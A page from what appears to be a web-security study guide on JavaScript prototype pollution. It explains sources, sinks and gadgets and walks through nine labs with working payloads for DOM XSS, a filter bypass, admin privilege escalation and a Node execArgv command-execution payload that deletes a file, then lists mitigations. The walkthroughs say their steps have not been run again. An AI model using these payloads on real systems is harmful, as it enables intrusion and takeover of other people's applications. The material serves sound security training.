[Home](../README.md) / [All topics](README.md) / Browser attacks

# Prototype pollution

> **In plain words:** One changed template affects every object in a JavaScript program.

Every JavaScript object has a family. Whisper something to the great-grandparent, and the whole family believes it. Whisper "isAdmin is true", and suddenly everyone is an admin.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Key terms](#key-terms) · [Pollution sources](#pollution-sources) · [Pollution sinks](#pollution-sinks) · [Pollution gadgets](#pollution-gadgets) · [Labs: in the browser](#labs-in-the-browser) · [Labs: on the server](#labs-on-the-server) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (9)</b></summary>

1. [DOM XSS via prototype pollution](#lab-dom-xss-via-prototype-pollution)
2. [Alternative pollution vector](#lab-alternative-pollution-vector)
3. [Flawed sanitization](#lab-flawed-sanitization)
4. [Pollution via browser APIs](#lab-pollution-via-browser-apis)
5. [Pollution in third-party libraries](#lab-pollution-in-third-party-libraries)
6. [Privilege escalation](#lab-privilege-escalation)
7. [Detecting pollution when nothing is reflected](#lab-detecting-pollution-when-nothing-is-reflected)
8. [Bypassing flawed input filters](#lab-bypassing-flawed-input-filters)
9. [Remote code execution](#lab-remote-code-execution)

</details>

## So, what is it?

JavaScript objects inherit properties from a shared prototype. If an attacker can add a property to it, other objects receive that property too.

## Impact: why should you care?

A rumour spreads quickly in this family:

- **In the browser:** usually DOM XSS, with everything that follows from it.
- **On the server:** admin rights, changed behaviour, denial of service or code execution.
- One change affects every object, so it can also break the site for everybody. Test carefully.

## Key terms

| Term | Meaning | Example |
|---|---|---|
| Object | A set of key and value pairs | `{username: "wiener"}` |
| Method | A function that belongs to an object | `user.login()` |
| Source | Where input from an outside party enters | `document.cookie` |
| Sink | A function that can run or display it | `eval()`, or `alert()` in tests |
| Gadget | Existing code that passes the property to a sink | `alert(obj.message)` |

## Pollution sources

### a. Through the URL

```text
https://vulnerable-website.com/?__proto__[evilProperty]=payload
```

Unsafe merging code then does this, which affects all objects:

```javascript
targetObject.__proto__.evilProperty = 'payload';
```

### b. Through JSON

`JSON.parse()` treats `__proto__` as an ordinary key, so it stays in the object:

```javascript
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');

objectLiteral.hasOwnProperty('__proto__');   // false
objectFromJson.hasOwnProperty('__proto__');  // true
```

When the app later merges that object, the prototype can be changed. An example that aims for admin rights:

```json
{"__proto__": {"admin": true}}
```

## Pollution sinks

A sink is a JavaScript function or page element that runs scripts or system commands and can be reached through the polluted property.

## Pollution gadgets

A gadget is existing code that reads a property nobody set. If you set it on the prototype, that code uses your value. The labs below show several.

## Labs: in the browser

We start in the browser, then take the same idea to the server.

**DOM Invader**, in Burp's browser, can find sources and gadgets for you. Turn on its prototype pollution option.

### Lab: DOM XSS via prototype pollution

**Your goal:** Show an alert.

**The method:** A script loads a file from `config.transport_url`, which is never set. We set it on the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Open `/?__proto__[foo]=bar`. In the console, `Object.prototype` now contains `foo`.
2. Read `searchLogger.js` and find `transport_url`.
3. Open:

```text
/?__proto__[transport_url]=data:,alert(1);
```

### Lab: Alternative pollution vector

**Your goal:** Show an alert.

**The method:** The brackets don't work here, but a dot does. The gadget is `sequence`, which goes into `eval()`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Open `/?__proto__.foo=bar` and check `Object.prototype`.
2. Find `manager.sequence` in the script. The code adds `1` to it, which would break your payload.
3. End with a minus sign to keep it valid:

```text
/?__proto__.sequence=alert(1)-
```

### Lab: Flawed sanitization

**Your goal:** Show an alert.

**The method:** The site removes `__proto__`, but only once. Hide one inside another.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. See that the normal payload is removed.
2. Open:

```text
/?__pro__proto__to__[transport_url]=data:,alert(1);
```

### Lab: Pollution via browser APIs

**Your goal:** Show an alert.

**The method:** The developer protected `transport_url` with `Object.defineProperty()` but forgot its `value`. The browser looks for it on the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Find `Object.defineProperty` in `searchLoggerConfigurable.js`. No `value` is given.
2. Open:

```text
/?__proto__[value]=data:,alert(1);
```

### Lab: Pollution in third-party libraries

**Your goal:** Show the victim's cookie.

**The method:** The gadget is hidden in a library, so let DOM Invader find it. It is `hitCallback`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Turn on prototype pollution in DOM Invader and reload the page. It finds a source in the URL hash.
2. Click **Scan for gadgets**, then **Exploit** to confirm.
3. Put this on the exploit server and deliver it:

```html
<script>
location="https://YOUR-LAB-ID.web-security-academy.net/#__proto__[hitCallback]=alert%28document.cookie%29"
</script>
```

## Labs: on the server

These labs use the address form on **My account**, which sends JSON. If you break the server, use the lab's **Restart node application** button.

### Lab: Privilege escalation

**Your goal:** Become an admin and delete `carlos`.

**The method:** The reply shows `isAdmin: false`. Set it for everybody through the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Update your address and send the request to Repeater.
2. Add this to the JSON:

```json
"__proto__": {
  "isAdmin": true
}
```

3. The reply now says `isAdmin: true`.
4. Refresh the page, open the admin panel and delete `carlos`.

### Lab: Detecting pollution when nothing is reflected

**Your goal:** Prove the pollution without damaging the site.

**The method:** Change something harmless, such as the status code used for errors.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Send broken JSON, for example with a missing comma. Note the error's `status`.
2. Repair it and add:

```json
"__proto__": {
  "status": 555
}
```

3. Break the JSON again. The error now says `555`.

### Lab: Bypassing flawed input filters

**Your goal:** Become an admin and delete `carlos`.

**The method:** `__proto__` is filtered, but `constructor.prototype` leads to the same place.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Confirm that the `__proto__` version changes nothing.
2. Add this instead:

```json
"constructor": {
  "prototype": {
    "isAdmin": true
  }
}
```

3. Refresh the page, open the admin panel and delete `carlos`.

### Lab: Remote code execution

**Your goal:** Delete `/home/carlos/morale.txt`.

**The method:** The admin's maintenance jobs start new Node processes. `execArgv` adds options to them, including code to run.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. In the address request, add:

```json
"__proto__": {
  "execArgv": [
    "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
  ]
}
```

2. Open the admin panel and click **Run maintenance jobs**.

## Mitigation: how do we fix it?

How do you stop a rumour? Don't let strangers near the grandparents:

- Block the keys `__proto__`, `constructor` and `prototype` when merging objects. A list of allowed keys is even better.
- Create objects without a prototype: `Object.create(null)`.
- Use `Map` and `Set` for data that comes from users.
- Freeze the prototype with `Object.freeze(Object.prototype)` after testing.
- Keep libraries updated.

---

### Before you go

Strange topic, isn't it? If it finally makes sense, you've done well. Next, let's listen in on a phone call.

Previous: [Cross-origin resource sharing (CORS)](25-cors.md) | Next: [WebSocket vulnerabilities](27-websockets.md)
